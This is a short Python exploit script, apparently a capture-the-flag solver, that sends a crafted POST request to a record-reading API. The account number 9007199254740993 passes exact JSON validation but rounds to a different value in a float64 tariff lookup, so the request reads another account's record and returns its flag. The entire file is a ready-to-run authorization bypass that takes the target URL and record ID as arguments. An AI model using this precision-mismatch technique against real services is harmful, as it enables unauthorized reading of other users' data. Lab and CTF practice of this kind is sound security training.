#!/usr/bin/env python3
"""Generation 11: exact JSON account validation versus float64 tariff lookup."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    # 2^53+1 is distinct in decimal, but rounds to 2^53 in float64.
    options = {"tariff_class": "priority", "account": 9007199254740993}
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
